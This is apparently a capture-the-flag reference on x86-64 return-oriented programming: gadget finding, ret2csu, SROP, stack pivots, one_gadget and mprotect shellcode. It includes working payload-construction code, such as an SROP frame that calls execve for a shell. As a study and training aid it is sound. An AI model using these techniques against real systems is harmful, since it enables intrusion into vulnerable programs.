# Gadgets, ret2csu, SROP, pivots, one_gadget

---

## Finding gadgets

```bash
ROPgadget --binary libc.so.6 > gadgets.txt
# or
ropper -f libc.so.6 --search "pop rdi"
```
`scripts/recon.sh` prints the standard set. For `syscall ; ret` that ROPgadget sometimes misses, **byte-scan** `0f 05 c3`:
```python
import re; d=open("libc.so.6","rb").read(); print(hex(re.search(b"\x0f\x05\xc3",d).start()))
```

## The standard set (x86-64 SysV)

```
pop rdi ; ret              arg0
pop rsi ; ret              arg1
pop rdx ; ret              arg2   (modern libc: often only `pop rdx ; pop rbx ; ret`)
pop rcx ; ret              arg3 (syscall arg4 is r10, not rcx!)
pop r10 ; ret              syscall arg4
pop r8  ; ret              arg5
pop rax ; ret              syscall number
syscall ; ret
ret                        alignment pad (fix movaps)
leave ; ret                stack pivot (rsp<-rbp; rbp<-[rbp])
pop rsp ; ret              stack pivot (direct)
mov qword ptr [rdi], rsi ; ret     write-what-where gadget
xchg / add rsp, N ; ret    misc
```
Syscall ABI: `rax`=nr, args `rdi, rsi, rdx, r10, r8, r9`. (Note **r10** for arg4, not rcx — rcx is clobbered by `syscall`.)

---

## ret2csu (no `pop rdx`, pre-2.34)

`__libc_csu_init` has two gadgets:
```
# gadget 1 (pops)
pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
# gadget 2 (moves + call)
mov rdx, r15 ; mov rsi, r14 ; mov edi, r13d ; call [r12 + rbx*8]
```
Set `rbx=0, rbp=1` (so `rbx*8` indexes and the `cmp rbx,rbp; jne` loop exits), `r12=&func_ptr`, `r13/r14/r15 = edi/rsi/rdx`. Gives controlled 3-arg call. Gone/altered in fully modern builds — verify the bytes exist.

---

## SROP (sigreturn-oriented)

When you have stack control but almost no gadgets. Need `pop rax; ret` (set 15) + a `syscall`. Lay a `SigreturnFrame` on the stack; `sigreturn` restores **all** registers from it.
```python
frame = SigreturnFrame()
frame.rax = 59            # execve
frame.rdi = binsh; frame.rsi = 0; frame.rdx = 0
frame.rip = syscall_gadget
payload = offset*b"A" + p64(pop_rax) + p64(15) + p64(syscall) + bytes(frame)
```
For ORW under seccomp, chain three SROP frames (open/read/write) or just ROP.

---

## Stack pivots

Small overflow (room for 1–2 gadgets) → move to a big buffer you control:
- `leave ; ret`: sets `rsp = rbp; pop rbp` then `ret` pops next. Pre-set a fake `rbp` = (pivot_target - 8) and put your chain at pivot_target.
- `pop rsp ; ret`: direct `rsp = <your buffer>`.
- `add rsp, 0xNN ; ret`: skip forward within a buffer.
- Migration pattern: stage-1 overflow reads a big payload into bss (`read(0, bss, big)`), then `leave;ret`/`pop rsp` into bss.

---

## one_gadget (shell in a single jump)

```bash
one_gadget ./libc.so.6
```
Each result has **constraints** (e.g. `[rsp+0x30]==NULL`, `rax==0`, `rdx==0`). Satisfy them at the call site. When a stack write puts you at a saved return with a clean-ish register state, a one_gadget is the shortest finisher (non-seccomp only). If none fit, fall back to a `system`/`execve` ROP.

---

## mprotect + shellcode (when RWX reachable, no seccomp on mprotect)

If you can call `mprotect(page, len, 7)` and jump to a buffer you filled with shellcode: `pop rdi=page&~0xfff; rsi=len; rdx=7; call mprotect; ret->shellcode`. Rare when NX+seccomp, but handy on looser challenges.
